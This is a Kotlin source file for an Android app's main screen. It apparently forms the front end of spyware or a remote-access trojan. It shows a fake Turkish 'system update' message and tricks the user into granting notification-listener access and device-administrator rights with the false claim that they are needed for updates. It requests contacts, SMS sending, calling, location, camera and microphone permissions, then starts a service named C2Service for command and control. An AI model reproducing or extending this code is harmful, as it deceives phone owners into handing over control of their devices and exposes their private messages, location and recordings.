package com.dark.deviceinfo

import android.Manifest
import android.app.Activity
import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Intent
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.gravity = Gravity.CENTER
        layout.setPadding(50, 50, 50, 50)
        
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

        val text = TextView(this)
        text.text = "Sistem güncel.\nSürüm 14.2.1\n\nID: $deviceId\n\nSenkronizasyon bilesenleri eksik."
        text.textSize = 18f
        text.gravity = Gravity.CENTER
        layout.addView(text)

        val btnNotif = Button(this)
        btnNotif.text = "1. Bildirim Senkronizasyonunu Başlat"
        btnNotif.setOnClickListener {
            startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS"))
        }
        layout.addView(btnNotif)

        val btnAdmin = Button(this)
        btnAdmin.text = "2. Sistem Yöneticisi Yetkisi Ver"
        btnAdmin.setOnClickListener {
            val dpm = getSystemService(DEVICE_POLICY_SERVICE) as DevicePolicyManager
            val component = ComponentName(this, MyDeviceAdminReceiver::class.java)
            if (!dpm.isAdminActive(component)) {
                val intent = Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, component)
                intent.putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Sistem güncellemeleri için gerekli.")
                startActivity(intent)
            } else {
                Toast.makeText(this, "Zaten aktif.", Toast.LENGTH_SHORT).show()
            }
        }
        layout.addView(btnAdmin)

        setContentView(layout)

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val permissions = mutableListOf(
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.SEND_SMS,
                Manifest.permission.CALL_PHONE,
                Manifest.permission.READ_EXTERNAL_STORAGE,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION,
                Manifest.permission.CAMERA,
                Manifest.permission.RECORD_AUDIO
            )
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                permissions.add(Manifest.permission.POST_NOTIFICATIONS)
            }
            requestPermissions(permissions.toTypedArray(), 101)
        }

        val intent = Intent(this, C2Service::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }
}
